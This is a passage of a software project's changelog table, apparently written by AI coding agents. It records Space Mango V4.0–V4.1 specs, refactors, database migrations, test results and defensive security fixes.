| `4.1.0-final` | 2026-11-28 | Antigravity Agent + Swarm (`dev-e2e`, `architect-w2b2`, Live QA & DB Auditors) | **Space Mango V4.1 Wave 3 Completed, Live Migrated, Multi-Persona Verified & Hotfixed (`V41-10`, `V41-19`, `c0c5806`)**: (1) **`V41-10` (`8780d19`, `313a3f6`)**: Shipped 5 real-browser Playwright V4 specs (`day0-build`, `multiturn-nebula`, `living-doc-blocks`, `tier-b-widget` with live 2-tab Phoenix WS Realtime sync + CSP exfil block, `portability-shortcuts`) passing `10/10` on Chromium + WebKit (`11.6s`, `0` console errors) and wired into `.github/workflows/ci.yml` (`D9` resolved); (2) **Live Supabase Migration & Audit**: Applied `v41_due_at_index` (`20261127202338`) live on `hnhjvqawapvethogmndl` (`34/34` `public` tables `100%` RLS, `0` `42501` denials, `0` 5xx, `0` post-hotfix SQL errors); (3) **`V41-19` Multi-Persona Live Simulation (`34de7f5`)**: Verified `12/12` scenarios & `6/6` active RBAC `403`/redaction probes across 4 isolated synthetic accounts (`Maya`, `Arjun`, `Priya`, `Ravi`, `44` live calls, `p50: 115.98ms`, `p95: 520.60ms`, `0` 5xx); (4) **Gate 5 Live QA Hotfix (`c0c5806`)**: Guarded undefined `TableBlock` `fieldIds` in `blocks/table/index.tsx` and centralized bundled icon resolution (`resolveAppIconSrc` in `desk/desk-helpers.ts`) eliminating unknown-slug `404`s; initial Desk JS verified at `218.88 KB <= 220 KB` gzip. Permanent Entry #2 + screenshot logged in `QA_VERIFICATION_LOG.md`. |
| `4.1.0-w2b2` | 2026-11-27 | Antigravity Agent + Swarm (`dev-blocks`, `dev-desk`, `dev-perf`, `dev-persona-harness`, `architect-w2b2`) | **Space Mango V4.1 Wave 2b-2 + `V41-19` Harness Shipped & Architect-Reviewed Locally (`V41-06`, `V41-15`, `V41-07`, `V41-16`, `V41-04`, `V41-19` scripts)**: Executed all frontend modularization, universal Living Docs, keyboard shortcuts, bundle diet, and persona harness scripts across 4 disjoint worktrees with Principal Architect (`Gemini 4 Carbon`) pre-merge review: (1) **`V41-06` & `V41-15`**: Split `BlockRenderer.tsx` (`4,041 → 7` lines) into 41 files under `blocks/**` (max `386` lines) with raw `() => import(...)` lazy factories, `BlockErrorBoundary`, and `IntersectionObserver` `LazyMount`; unified `LivingDocCard.tsx` `SpaceEmbedNode` (`{ block: SpaceBlock }` + 21-block `/` menu + legacy 6-component reader, deleting `case "space-embed"`), wired Pin-to-Card / Insert-into-Doc in `NebulaMessageBlocks.tsx`, and delegated `store/shared.js` `redactRestrictedDocEmbeds` to `@space-mango/spec`; (2) **`V41-07` & `V41-16`**: Split `SpaceDesk.tsx` (`4,278 → 382` lines) into 23 modules under `desk/**` (max `583` lines) with `ChatRuntime` adapter, strictly 1 multiplexed Supabase Realtime channel per Space (`useRealtimeSpace` shared with `PopoutCardPage`), declarative `desk/shortcuts.ts` registry, lazy `$0-LLM` `CommandPalette` (`Mod+K`, `> add card`, inline `$0-LLM` `> new poll`), `Mod+J`, and deterministic `Escape` stack; (3) **`V41-04`**: Added Vite `manualChunks` (`vendor-react`, `vendor-tiptap`, `vendor-recharts`, `vendor-tanstack`, `vendor-supabase`, `vendor-zod`), gated legacy V2 behind `ENABLE_LEGACY_V2_BUNDLE=false`, and added BFS static-closure `scripts/check-bundle-budget.js` + Lighthouse LCP CI gate (**`218.25 KB <= 220.00 KB` gzip**, down from `~571 KB` gzip, resolving `D3`, `D8`, `D14`); (4) **`V41-19` scripts**: Shipped `scripts/provision-persona-accounts.mjs` & `scripts/run-persona-simulation.mjs` (zero hardcoded secrets, `--cleanup`, Track A Maya↔Arjun + Track B Priya↔Ravi + 6 RBAC probes). Verified locally: `84/84` root tests, `93/93` backend suites, `97/97` offline evals, `0` ESLint errors, `0` build errors, `218.25 KB` gzip bundle budget PASS. |
| `4.1.0-w2b1` | 2026-11-27 | Antigravity Agent + Swarm (`dev-backend-split`, `dev-assistant`, `architect-w2b1`) | **Space Mango V4.1 Wave 2b-1 Shipped & Architect-Reviewed Locally (`V41-08`, `V41-18`, `V41-09`)**: Executed backend modularization and Personal Assistant expansion across 2 disjoint worktrees with Principal Architect (`Gemini 4 Carbon`) pre-merge review catching and resolving 8 real issues (`pool` export on Postgres store, CSV/saveDoc/forgetMemory parity, recursive `block.children` ACLs, Supavisor `SET LOCAL` contract test, `UPDATE` `due_at` trigger recomputation, `actorUuid` 1-query CTE with `space_docs`, fail-closed ACLs on omitted role keys/nested blocks, and linked `memory_edges` hard-forget): (1) **`V41-08`**: Split `store.js` (`239` lines) and `postgres-store.js` (`195` lines) into 13 domain modules under `modules/v3/store/*` (all `<= 572` lines), added 26-test `store.contract.test.js`, achieved `0` ESLint errors in `space-mango-web` with CI lint gate (`D12` resolved); (2) **`V41-18` & `V41-09`**: Added `202612010004_v41_due_at_index.sql`, `search-service.js`, `memory.js`, Tools #12–#14 (`search_my_spaces`, `manage_memory`, `query_connector`), `~150`-token `buildSpaceOutline`, `>3`-turn `tool_result` compaction, and 20-pair `evals/memory-recall.json` (marking `pgvector` HNSW `[DEFERRED per OD-4 / V41-09]`, resolving `D7` and `D15`). Full local verification green: `83/83` root `npm test`, `93/93` backend suites, `97/97` offline evals, `0` lint errors, and `0` web build errors. |
| `4.1.18-spec` | 2026-11-27 | Antigravity Agent (Product Architect & QA Lead) | **Added `V41-19` Multi-Persona Synthetic User & Team Simulation Suite**: Added W3 final acceptance ticket **`V41-19`** (summary row, full Senior PM spec with Locked ADR & Hard ACs, and §7.5.G wave diagram update) defining 4 isolated dummy persona accounts (`Maya` solo consumer, `Arjun` friend/family co-editor, `Priya` SMB owner, `Ravi` employee member/RBAC probe) with cross-persona invites/approvals/remixing plus a concurrent background Server & DB Telemetry Tracer archiving full UX feedback, server call traces, and screenshots into `QA_VERIFICATION_LOG.md` (`20` V4.1 tickets + `9` V4.2 tickets = `29` total). |
| `4.1.0-w2a.2` | 2026-11-27 | Antigravity Agent | **Mandatory Agentic QA Gate & Indestructible Verification Log**: Updated `AGENTS.md` and `MASTER_DOCUMENTATION.md` §8 to enforce the 5-stage zero-bypass agentic build gate (isolated worktrees + Principal Architect review → full automated tests + 97-case offline evals → Live Browser QA subagent with screenshots → Live Supabase DB & 24h logs audit subagent → mandatory hotfix re-verification). Created append-only `QA_VERIFICATION_LOG.md` seeded with Entry #1 (`v4.1.0-w2a.1`) and permanent screenshots staged in `docs/assets/qa/`. |
| `4.1.0-w2a.1` | 2026-11-27 | Antigravity Agent (Live Browser QA + Supabase Logs Hotfix) | **Fixed 3 Production Bugs Caught by Live Browser & Supabase Logs Audit**: (1) Added safe `default:` & status normalization (`completed`/`running`/`queued`) in `NebulaMessageBlocks.tsx` `buildStatusMeta()`, eliminating the uncaught `TypeError: Cannot read properties of undefined (reading 'bg')` crash when opening Nebula Chat; (2) Fixed Postgres `23502` NOT NULL violation (`tenants.kind`) in `subagent-runtime.js` `recordAiUsageToPostgres` (`INSERT INTO public.tenants (id, kind, name, owner_user_id) VALUES ($1, 'personal', ...)`); (3) Mapped legacy `"mango"` icon slug to `/brand/space-mango-orbit.png` in `PopoutCardPage.tsx`, `HomePinsTray.tsx`, and `SpaceDesk.tsx`, eliminating `/assets/app-icons/mango.svg` 404s. |
| `4.1.0-w2a` | 2026-11-27 | Antigravity Agent + Swarm (`dev-spec`, `dev-telemetry`, `dev-evals`, `architect-w2`) | **Space Mango V4.1 Wave 2a Shipped, Architect-Reviewed & Live Migrated (`V41-17`, `V41-14`, `V41-05`, `V41-12`)**: Executed 4 core platform tickets across 3 isolated worktrees with mandatory Principal Architect (`Gemini 4 Carbon`) review before merge: (1) **`V41-17` & `V41-14` (`af9e3a4`)**: Extracted `@space-mango/spec` internal workspace package (`packages/space-spec/`, pure ESM + `zod` only), deleted duplicated 799-line `v3-desk/types.ts` and 218-line `OpenUiViewRenderer.tsx` regex parser, built `defineBlock` Zod discriminated registry + `stack`/`columns`/`section`/`living-doc` recursive rendering in `BlockRenderer.tsx`, recursive `sanitizeDocumentForRemix`, and `builder.js` auto-generated catalog + error-path delta repair (`repairCount` + merged token usage); (2) **`V41-05` (`9984e5a`)**: Applied live Supabase migration `v41_telemetry_columns` (`ttft_ms`, `total_ms`, `tokens_in`, `tokens_out`, `model_used`, `fallback_count`, `started_at`, `ready_at`, `repair_count` + partial indexes), wired Postgres usage/job recording with SSL CA support, `POST /api/v3/telemetry/vitals`, and 10%-sampled zero-PII `vitals.ts` beacon; (3) **`V41-12` (`0b12c94`)**: Shipped **97-case** 6-suite eval harness (`scripts/run-evals.js --mode=offline` in PR CI + `--mode=live`). **Verified Baseline Scorecard (`63ms` offline):** `routing_acc: 1.0`, `typo_yes_acc: 1.0`, `first_pass_valid: 1.0` (`median_tokens: 284`), `diff_additive_rate: 1.0`, `redteam_block_rate: 1.0`, `pa_acc: 1.0` (`spurious_builds: 0`), `jargon_hits: 0`. Full verification green: `83/83` root `npm test`, `58/58` backend suites, and clean `space-mango-web` build (`3,241` modules, `0` errors). |
| `4.1.0-w1.1` | 2026-11-27 | Antigravity Agent | **Pre-Production Free-Tier Priority & Timeout Tuning (`nebula-llm.js`, `nebula-orchestrator.js`)**: Set `nvidia/nemotron-3.5-super-vl:free` as #1 default priority ahead of `deepseek/deepseek-chat-v3-0324` until production launch; updated `parseModelChain` to preserve exact configured order; increased default timeouts to `30s` Nebula first-token / `90s` stream total / `60s` Builder to accommodate free-tier response latency. |
| `4.1.0-w1` | 2026-11-27 | Antigravity Agent + Swarm (`dev-security`, `dev-llm`, `dev-platform`, `architect`) | **Space Mango V4.1 Wave 1 Shipped, Architect-Reviewed & Live Migrated (`V41-01`, `V41-02`, `V41-03`, `V41-11`, `V41-13`)**: Executed all 5 Wave 1 P0 tickets in isolated shared worktrees with mandatory Principal Architect (`Gemini 4 Carbon`) review gate before every merge (catching and fixing entity-encoded URL/bare `location=`/`@import`/proxy CSP edge cases, default DeepSeek residency pinning + 60s stream guard, `SECURITY DEFINER` `REVOKE EXECUTE FROM PUBLIC`, production `pg.Pool` lazy wiring + single-query multi-row `product_events` batch insert, `ten_<16-hex>` RLS alignment, and `$0-LLM` `/nebula/decisions` rate-limit exemption). Merged cleanly into `main` (`efe39a0`, `06e6438`, `128e878`), applied live Supabase migrations `v41_rate_limits` & `v41_product_events` on `hnhjvqawapvethogmndl` (`23 → 26` live tables), and verified full combined Node + root + frontend build suites 100% green. |
| `4.1.17-spec` | 2026-11-27 | Antigravity Agent (Principal Architect & Senior PM) | **Locked Architectural Decisions & Tightened Acceptance Criteria on All 28 Tickets (`V41-00`..`V41-18`, `V42-01`..`V42-09`)**: Added an explicit **`Architectural Decision (Locked)`** section and expanded verifiable checkbox **`Hard Acceptance Criteria`** on every single V4.1 and V4.2 ticket so 100% of the 4-role panel's security, scalability, wave-ordering, and fluid-UX decisions are directly testable and self-contained at the ticket level. Added `supabase/migrations/202612150000_v42_record_links.sql` (`V42-01`) and `supabase/migrations/202612150003_v42_ai_task_cache.sql` (`V42-09`) to Owned Files. |
| `4.1.16-spec` | 2026-11-27 | Antigravity Agent (4-Role Expert Panel Synthesis + Final Decision) | **4-Role Panel Vetting, Redis Triggers (`OD-3`) & Rust Verdict (`OD-7`)**: Conducted parallel architectural & ticket vetting across Visionary Product Leader, Senior PM, Principal System Architect, and Scalability Expert (`V41-00`..`V41-18`, `V42-01`..`V42-09`) and folded all winning upgrades: (1) **Wave & Telemetry**: Pulled `V41-11` (WAS telemetry + client batching) to W1; split W2 into `W2a` (Platform & offline evals) and `W2b` (Fluid UI & Assistant); gated `V41-18` `manage_memory` on `V41-09`'s 20-pair benchmark; (2) **Scalability & Security**: Added O(1) `user_daily_ai_spend` counter + `ephemeral-store.js` adapter (`V41-03`), Upstash Redis triggers (`OD-3`), **Rust verdict (`OD-7`: stay TypeScript/Node 22+; reject Rust backend rewrite)**, raw `() => import(...)` lazy factories + `IntersectionObserver` embeds (`V41-06`), 1 multiplexed Realtime channel per Space (`V41-07`), indexed `due_at` single-query briefing (`V41-18`), zero-eval AST formula evaluator + `space_record_links` table + write-time DAG cycle guard (`V42-01`), `hiddenFieldIds` field-taint check (`V42-02`), persisted `causation_depth` + `pgmq`/`pg_cron` + `runAs: 'trigger_actor'` (`V42-05`), pre-connect resolved-IP SSRF guard (`V42-08`), `202612150003_v42_ai_task_cache.sql` migration (`V42-09`), and keyset pagination (`V42-07`); (3) **Fluid UX & Scope Discipline**: Split `V42-06` into W1 Drop-Anything CSV/Paste Import (`V42-06a`) + W2 `run_batch_script` (`V42-06b`), added **"Preview as Member"** (`V42-02`), 1-click **Day\|Week\|Month** chart pills (`V42-03`), **"When → Then"** dry-run automation cards (`V42-05`), **"Sparkle Anywhere"** (`V42-09`), and tucked `mcp_server`/`webhook` under Advanced (`V42-08`). |
| `4.1.15-spec` | 2026-11-27 | Antigravity Agent (PM + Architect Runtime Refinements) | **Folded 4 Lean `agy-dart`/Code Mode Runtime Optimizations**: Added (1) Prompt Prefix Stability (KV-cache ordering) to `V41-02`; (2) `<= 4 KiB` serialized output cap in `V41-13` (`codemode.js`) and `V41-18` (`query_connector`); (3) in-memory `dryRun` + exact error-delta 1-shot repair to `V41-14` (and batch `dryRun` to `V42-06`); (4) ~150-token `buildSpaceOutline` + in-memory compaction of `tool_result` bodies older than 3 turns to `V41-18` (explicitly deferring DB thread-checkpoint summarizer until telemetry warrants it). Zero new tickets, zero new DB migrations. |
| `4.1.14-spec` | 2026-11-27 | Antigravity Agent (Product Architect Editorial Polish) | **Removed Conversational/Debate Artifacts**: Stripped superseded OpenUI Lang debate text (§7.5.K) and all back-and-forth phrasing (*"owner challenge"*, *"pending owner sign-off"*, *"Architect Verdict"*, struck-through overrides) from the active specification body; consolidated §7.5.K–N cleanly (`K`: Unified Block Tree & Living Docs, `L`: Keyboard Shortcuts, `M`: `@space-mango/spec` Packaging, `N`: Enterprise Audit & Agent-Load Scaling) with all cross-references synced. Full historical decision trail remains intact in immutable §9. |
| `4.1.13-spec` | 2026-11-27 | Antigravity Agent (Product Architect — `V41-00` Consolidation) | **Executed `V41-00` Pre-V4.1 Spec Consolidation**: Rewrote all stale pre-V4.1 claims across §1.1, §1.2, §1.3.B, §1.4.2, §1.6, §2.1, §2.2, §3, §4.3, §5.1, §5.3, §5.4, §6.2, §7.1, and §8 to remove uninstalled `@assistant-ui/*` and `@openuidev/*` stack claims (formalizing in-house `NebulaMessageBlocks` + Typed Block Registry), document exact `v3_subagent_jobs` vs `tasks` ownership, and unify live database counts to **23 tables**. Marked `D1`, `D2`, `D5`, and `D6` as `RESOLVED (V41-00)` in §2.5 and `V41-00` as `DONE` in §7.5.C. |
| `4.1.12-spec` | 2026-11-27 | Antigravity Agent (Product Architect Final Pre-Commit Audit) | **Pre-Commit Quality & Governance Polish**: Added top-level navigable Table of Contents (strictly compliant with single-source-of-truth navigation rule); updated header version to `4.1.12-spec` and aligned Implementation Boundary tags; reordered §2.5 Drift Register sequentially (`D1`–`D15`); added V4.2 feature flags (`ENABLE_SPACE_AUTOMATIONS`, `ENABLE_V42_AGENT_POWERS`, `ENABLE_V42_APP_AI_PANELS`) to §7.2; synced `V41-12` eval count (`>= 70` cases across 6 suites) and V4.1 subheading (`V41-00`..`V41-18`); marked §7.5.K explicitly `[SUPERSEDED BY §7.5.L — Retained as Architecture Decision Record]` and removed duplicate struck-through `OD-1` row. Verified `0` malformed tables, `19/19` V4.1 tickets and `9/9` V4.2 tickets matched 1:1 between index tables and full PM specs. |
| `4.1.11-spec` | 2026-11-27 | Antigravity Agent (Senior PM & Product Architect) | **App-Embedded AI Powers (`V42-09`)**: Added W2 ticket **`V42-09`** to §7.6 extending `AppSpec.aiTasks` v2 for in-app multimodal capabilities: `ai-panel` block (cached in Postgres → `$0-LLM` reloads, `Generate / Refresh / Apply / Undo`), row & `image`-field **Review image** / **Fill from photo** / **Draft content** bindings in `table`, `gallery`, `kanban`, and `RowDetailDrawer`, optional budget-gated image generation to Supabase Storage, and strict `hiddenFieldIds` + `maxCostMicrocents` enforcement (`28` total tickets: `19` V4.1 + `9` V4.2). |
| `4.1.10-spec` | 2026-11-27 | Antigravity Agent (Senior PM & Product Architect) | **Declarative Agent Powers & Custom Skills (`V42-08`)**: Added W2 ticket **`V42-08`** (summary row + full Senior PM spec) to §7.6 defining a single domain-agnostic `AppSpec.powers[]` contract (`web_search`, `vision_extract`, `scheduled_briefing`, `mcp_server`, `webhook`, `custom_skill`) with explicit permission ceilings (`read` / `propose_write` / `auto_write_under_rule`), SSRF/credential isolation, remix-safe sanitization, and plain-English Powers toggle UI (`27` total tickets: `19` V4.1 + `8` V4.2, zero domain hardcoding). |
| `4.1.9-spec` | 2026-11-26 | Antigravity Agent (Senior PM & Product Architect) | **Personal Assistant Cross-Space Q&A, Memory & Connector Tools (`D15`, `V41-18`)**: Audited `nebula-tools.js` (`11` tools) for everyday personal-assistant queries and logged **Drift Item `D15`** (single-Space-only `query_records`/`edit_living_doc`, missing `manage_memory` and `query_connector` tools, no Answer-First routing policy). Added W2 ticket **`V41-18`** (full Senior PM spec) expanding Nebula to `14` tools (`search_my_spaces`, `manage_memory`, `query_connector`) with an Answer-First Personal Assistant policy, added a 10-case Personal Assistant Q&A suite to §7.5.E evals (now `70+` golden cases), and synced §7.5.G wave diagram (`V41-00`..`V41-18`, 19 V4.1 tickets total). |
| `4.1.8-spec` | 2026-11-26 | Antigravity Agent (Senior PM & Product Architect) | **Senior PM Full Ticket Specification Blueprint (`V41-00`..`V41-17` + `V42-01`..`V42-07`)**: Expanded all 25 tickets inside `MASTER_DOCUMENTATION.md` (§7.5.C and §7.6 — preserving single-source-of-truth governance with zero parallel spec files) into complete, standalone-readable PM engineering specs with Wave, Priority, Owner Role, Dependencies, Product Demand, Architectural & Structural Demand, Detailed Technical Specification, strict Owned Files boundaries, and verifiable checkbox Hard Acceptance Criteria. |
| `4.1.7-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **Completed V4.1 & V4.2 Ticket Backlogs (`V41-17` + `V42-01`..`V42-07`)**: Added explicit W2 ticket `V41-17` (`@space-mango/spec` internal workspace package extraction & deletion of duplicated 799-line `types.ts`) to §7.5.C and synced §7.5.G diagram. Added **§7.6 Space Mango V4.2 — Enterprise & Agentic Scale Backlog** with 7 wave-ordered, gate-driven tickets covering relational fields (`V42-01`), row/field-level permissions (`V42-02`), multi-entity declarative queries (`V42-03`), 2-pass layered Builder (`V42-04`), `$0-LLM` Code Mode saved automations (`V42-05`), batch multi-step Nebula + CSV import-transform (`V42-06`), and demand-triggered enterprise governance/audit export (`V42-07`). |
| `4.1.6-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **Enterprise Readiness Audit & Agent-Load Scaling (§7.5.O)**: Documented honest gap audit between `AppSpec v4.0` (~80% operational/team apps covered) and complex enterprise apps, identifying the exact 5 additive V4.2 primitives (`relation`/`rollup`/`formula` fields, row/field-level permissions, `AppSpec.automations[]` stateful workflows, multi-entity `groupBy`/join declarative queries, and deferred enterprise SSO/audit export). Defined the 2-Pass Layered Build (`Scaffold → Hydrate`) for complex 3+ entity Spaces so every individual LLM call stays ~300–600 tokens ("Notion-doc simple") even on DeepSeek-class models. |
| `4.1.5-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **Grammar & Block Spec Packaging Strategy (`OD-6`, §7.5.N)**: Evaluated separating the block grammar/spec into an external SDK. Recommended a two-stage strategy: extract into an internal monorepo workspace package (`packages/space-spec` → `@space-mango/spec`, pure ESM + `zod` only, zero DB/React/network deps) as part of `V41-14` so `fluid-workspace` and `space-mango-web` share one source of truth (eliminating the 799-line duplicated `types.ts` and decoupling from legacy `zero-dom-virtual-layout`), and defer external npm publishing/separate repo until 3rd-party plugin authors or external runtimes require it post-V4.2. |
| `4.1.4-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **Keyboard Shortcuts & `$0-LLM` Quick Command System (`V41-16`)**: Added §7.5.M specifying a single declarative `shortcuts.ts` registry powering `useKeyboardShortcuts`, a zero-chrome `Mod+K` Quick Jump Command Palette, `Mod+J` Chat toggle, `Mod+1..9` Card/Pin jump, `Mod+[/]` Card tab navigation, `Mod+Shift+M/F/S` minimize/fullscreen/share, `Mod+/` (`?`) auto-generated cheat sheet, and deterministic `Escape` layer stack with strict input/Tiptap/iframe focus guards. Added ticket `V41-16` to W2 in §7.5.C and synced §7.5.G wave diagram. |
| `4.1.3-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **Notion-like Living Doc Integration & Unified Block Tree (Approach A vs. Approach B)**: Added §7.5.L comparing **Approach A (Unified JSON Block Tree + `defineBlock` Zod Registry + Universal Tiptap `spaceEmbed`, zero OpenUI dep)** against **Approach B (OpenUI Lang merge, §7.5.K)**. Recommended Approach A: replaces today's untyped 60-key `SpaceBlockProps` bag with a discriminated Zod union, adds 3 layout containers (`stack`, `columns`, `section`, max depth 3) + `living-doc` block, makes Tiptap `SpaceEmbedNode` a universal host for any registered block (auto-generating the `/` slash menu and retiring the 6-item `space-embed` shim and 218-line `OpenUiViewRenderer.tsx` regex parser), and keeps one JSON format across Cards, Living Docs, Chat pins, drag-and-drop, and DeepSeek-class structured output. Updated `OD-1`, `D14`, `V41-14`, and `V41-15` accordingly. |
| `4.1.2-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **OD-1 revised — Unified Card Contract (merge approach)**: After owner challenge, re-evaluated OpenUI as a *stored layout language over our own component registry* rather than a replacement format. Found **D14**: existing `view.openui` strings are parsed by a lossy regex (`OpenUiViewRenderer.tsx`), not OpenUI. Added §7.5.K: `AppSpec` owns data/permissions/queries/rules; OpenUI Lang (`view.openui` + `openuiVersion`) owns per-view layout, written once by the Builder and rendered deterministically (`$0 LLM`, never regenerated); one `defineComponent` + Zod registry generates prompt, validator, renderer and docs. Four simplicity rules, explicit non-adoption list, risk/exit register. New tickets `V41-14` (3-day go/no-go spike with measurable gates) and `V41-15` (rollout). §7.5.H item 3 and the original OD-1 row are marked superseded (not deleted). |
| `4.1.1-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **OD-1 / OD-2 analysis & Code Mode roadmap**: Added §7.5.H (in-house vs `assistant-ui` vs OpenUI scored on moat fit, delivery to first 10k users, traffic & team scalability, lock-in). Recommendation: in-house `AppSpec` block registry permanent as internal Block SDK; chat stays in-house behind a `ChatRuntime` adapter with a stated trigger for re-evaluating `assistant-ui`; OpenUI not adopted. Recorded owner decision **OD-2: DeepSeek-class models for Phase 1**, with guardrails (non-thinking variant for Nebula, provider pinning for data residency, eval-gated switch) in §7.5.I. Added §7.5.J Code Mode expansion (batched multi-step requests, saved `$0-LLM` Space Automations, formula fields, import/transform). New finding **D13**: `codemode.js` `node:vm` fallback is not a security boundary → ticket `V41-13` (fail closed). |
| `4.1.0-spec` | 2026-11-26 | Antigravity Agent (Product Architect Review) | **V4.1 "Harden, Measure, Modularise" Next-Build Specification**: Audited this document against repo `main` @ `4ac0556` and production bundle. Added **§2.5 Ground-Truth Drift Register** (12 findings), most importantly: (D1/D2) `@assistant-ui/*` and `@openuidev/*` are **not installed** — Nebula and Cards run on custom `NebulaMessageBlocks.tsx` / `BlockRenderer.tsx`; (D3) authenticated Desk ships ~571 KB gzip initial JS (`v3-desk` chunk 1.4 MB raw) against a `<1.5s` paint target; (D4) **Tier-B widget CSP `img-src https:` permits image-beacon data exfiltration** despite `connect-src 'none'`; (D8) 4k-line monolith files and ~900-line dual-store divergence; (D10) free-tier model with no fallback or rate limiting; (D11) no North Star, product telemetry, or LLM evals. Added **§7.5** (goals/non-goals, CI-enforced performance/quality/cost budgets, 13 wave-ordered tickets `V41-00`..`V41-12`, North Star = Weekly Active Spaces + activation funnel, eval harness design, open decisions `OD-1`..`OD-5`, exit criteria) and 6 V4.1 feature flags in §7.2. No code changed; no historic log rows altered. |
| `4.0.1` | 2026-11-26 | Antigravity Agent | **Space Mango V4.0 Live Vercel Production Deployment Verified**: Diagnosed initial deployment initialization failure (`BUILD_FAILED: Resource provisioning failed` caused by suspended Vercel Marketplace resource `supabase-red-kite`); after resource resumption, deployed commit `863e4a9` via Vercel CLI `67.0.0` (`ChPeLEXEyFNnaw41TGjSpDu7nL6L` / `space-mango-workspace-gurvjvzve-space-mango.vercel.app`, aliased to `https://space-mango-workspace.vercel.app`, ready in `5m`) and verified live production HTTP endpoints (`/: 200`, `/manifest.webmanifest: 200 application/manifest+json; charset=utf-8`, `/sw.js: 200`, `/popout/spc_test/crd_test: 200`, and `/api/health`: `{"ok":true,"database":"postgres","agent":"host-mediated"}`). |
| `4.0.0` | 2026-11-26 | Antigravity Agent + `v4-coder` + `v4-qa` | **Space Mango V4.0 Implementation Completed & Verified (`V4-01`..`V4-QA-02`)**: Executed all 15 detailed V4.0 tickets cleanly across 4 waves with zero file collisions: (1) **Schema & Live Migration (`V4-01`, `V4-02`)**: Expanded `src/v3/space-document.ts` (`13` `SpaceFieldType` values + `SpaceFieldMetadataV4`, `19` Tier-A `BlockType` values including `calendar`/`gallery`/`timeline`/`progress-bar`/`quick-log`/`streak-badge`/`filter-bar`/`poll` + Tier-B `custom-widget`, `upsert_custom_widget`/`remove_block`/`reorder_cards` diffs, remix preservation) and applied `supabase/migrations/202611250004_v4_hybrid_widgets_and_chat_blocks.sql` live on `hnhjvqawapvethogmndl` (`20 → 23` tables); (2) **Backend Engines & Multi-Turn Nebula (`V4-03`..`V4-09`)**: Built `widget-synthesizer.js` (`<= 98,304` byte validator + 18 forbidden API/tag checks), `poll-service.js`, `card-portability.js` (`moveCard`/`copyCard`/user-scoped `homePins`), `nebula-tools.js` (`11` Zod v4 AI SDK tools + `executePendingDecision` + multi-turn typo/confirmation fallback), `builder.js` V4 layout preservation, dual-store parity (`store.js` & `postgres-store.js` 13-type normalization + `clientId` idempotency), `widget_subagent`, 20-turn `nebula-orchestrator.js` (`streamText` + `stopWhen: stepCountIs(5)` + `stopNebulaTurn`), and all 9 V4 `/api/v3/*` routes in `router.js`; (3) **Frontend Hybrid Surfaces, Sandbox Bridge & PWA (`V4-10`..`V4-13`)**: Built `NebulaMessageBlocks.tsx`, `RowDetailDrawer.tsx`, `widget-bridge.ts` (`window.__spaceMango` + `VEIL_CSS` + `ResizeObserver`), `CustomWidgetFrame.tsx` (`sandbox="allow-scripts"`, CSP `connect-src 'none'`, private `MessageChannel`), `HomePinsTray.tsx`, `PopoutCardPage.tsx`, `manifest.webmanifest`, `sw.js`, `vercel.json` pop-out rewrite, and integrated Desk controls (`BlockRenderer.tsx`, `SpaceDesk.tsx`, `v3-desk.css`, `App.tsx`); (4) **Verification & Known Scope Boundaries (`V4-QA-01`, `V4-QA-02`)**: Authored `apps/fluid-workspace/test/v4-features.test.js` (`8` tests), verified `npm test` (`76/76`), combined HTTP contract suite `v3-router.test.js + v4-features.test.js` (`24/24`), strict frontend build (`3145` modules, `0` TS/Vite errors + asset & banned-jargon audits), and partial root package smoke (`npm run build`, `tsc --noEmit tests/package-consumer.ts`, `node scripts/package-smoke.js`; `consumer-bundle-smoke.js` skipped/failing only due to missing `esbuild` in root `node_modules`). Live post-push Vercel production deploy/browser check deferred until after push to `origin/main`. |
| `4.0.0-spec` | 2026-11-25 | Antigravity Agent | **Space Mango V4.0 Full Build Specification (Wabi v0.1.35 REA Synthesis + Multi-Turn Tool-Calling Nebula + Two-Tier Hybrid Surface Architecture + Card Portability/PWA)**: Locked complete implementation blueprint in `MASTER_DOCUMENTATION.md` prior to code execution: (1) **Static REA Baseline & Synthesis (Section 1.7)**: Recorded static client-bundle inspection of `/Applications/Wabi.app/Contents/Resources/app.asar` (`@sabi/desktop` `v0.1.35`, SHA-256 `af1dc24d0cd99822d11bcd16e6015761722817eb7861f904a913e213442fcb26`) and `/Users/harpreetkohli/Downloads/Wabi-mac-arm64.dmg` (SHA-256 `b4e986303c90006fab7225afee8241bc25487f4eac283ba4e5d71387e2c144dc`), preserving clear boundaries between observed desktop mechanisms and unobserved server internals; (2) **Multi-Turn Tool-Calling Nebula (Section 4.5 & 5.7)**: Specified 20-turn `nebula_messages` hydration into Vercel AI SDK `streamText` with `11` Zod v4 tools (`modules/v3/nebula-tools.js`), retiring the V3 regex waterfall and single-turn prompt, adding `widget_subagent` (`waitUntil`), structured `blocks_json` (`action_card`, `question_card`, `build_card`, `poll_card`), and `POST /api/v3/nebula/decisions` + `POST /api/v3/nebula/turns/:turnId/stop`; (3) **Two-Tier Hybrid Surface System (Sections 5.5 & 5.6)**: Defined Tier-A (`12+` field types including `textarea`, `currency`, `rating`, `progress`, `tags`, `datetime`, `email`, `url`, `image`; `19` native blocks adding `calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll` + `RowDetailDrawer`; and `builder.js` layout preservation stopping `enrichEntityWorkspace` overwrites) plus Tier-B (`custom-widget` inside `iframe[sandbox="allow-scripts"]` with `connect-src 'none'` CSP, `<= 96 KiB` static security validator `widget-synthesizer.js`, zero-flash `VEIL_CSS` reveal, `ResizeObserver` sizing, private `MessageChannel` `window.__spaceMango` CRUD/query bridge, and native host `requestAction` approval modal); (4) **Portability, Polls, PWA & Non-Destructive DB Plan (Sections 2.4, 3, 6.4, 7.2, 7.3, 8)**: Added `home_pins`, `space_polls`, and `space_poll_votes` (`20 → 23` tables via `202611250004_v4_hybrid_widgets_and_chat_blocks.sql`), `card-portability.js` (Move, Copy with/without data, Home Pins), `/popout/:spaceId/:cardId` + PWA shell, `5` V4 feature flags, `4` gated execution milestones (`V4-P1`..`V4-P4`), and strict V4 pre-deploy verification gates. |
